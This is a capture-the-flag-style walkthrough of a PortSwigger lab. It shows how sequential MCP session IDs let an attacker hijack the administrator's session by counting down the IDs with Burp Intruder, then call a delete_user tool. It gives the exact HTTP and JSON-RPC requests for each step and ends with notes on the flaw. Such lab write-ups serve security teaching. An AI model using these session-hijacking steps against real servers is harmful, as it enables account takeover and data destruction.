# Lab 05 — MCP session ID used for authentication

> **—** · [Official lab](https://portswigger.net/web-security/mcp/lab-mcp-session-id-used-for-authentication)

**Entry point:** `Mcp-Session-Id` header · **Technique:** Intruder brute force of sequential IDs

## Goal

Delete the user `carlos` through the shop's MCP server at `/mcp`. The
administrator is already connected. Log in with `wiener:peter`.

## Solution

1. Log in to your account and copy the API key shown on the **My account** page.
2. Send an `initialize` request to `/mcp` with your API key:

```
POST /mcp HTTP/1.1
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer YOUR-API-KEY

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}
```

   The response includes an `Mcp-Session-Id` header whose value is a **small number**.
3. Send a `tools/call` for `get_account_details` with the `Mcp-Session-Id`
   header, then **remove the `Authorization` header** and send it again — the
   request still succeeds, so the server identifies you by session ID alone:

```
POST /mcp HTTP/1.1
Content-Type: application/json
Accept: application/json, text/event-stream
Mcp-Session-Id: YOUR-SESSION-ID

{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"get_account_details","arguments":{}}}
```

4. Send this request to Burp Intruder. Add a payload position on the
   `Mcp-Session-Id` value and use a **Numbers** payload counting down from
   your own session ID to 1.
5. Start the attack. Find the response containing the `administrator` account
   details and note the session ID that produced it.
6. In Burp Repeater, set `Mcp-Session-Id` to the administrator's session ID and
   send a `tools/list` request — the list now includes `delete_user`.
7. Using the administrator's session ID, call `delete_user`:

```
{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"delete_user","arguments":{"username":"carlos"}}}
```

The user `carlos` is deleted — lab solved.

## Notes

- The session ID stopped being a routing key and became the **authentication
  token** — once issued, the API key is never re-checked.
- Sequential small session IDs make hijacking a trivial countdown with Intruder;
  session identifiers must be large, random, and always bound to the original
  credentials.
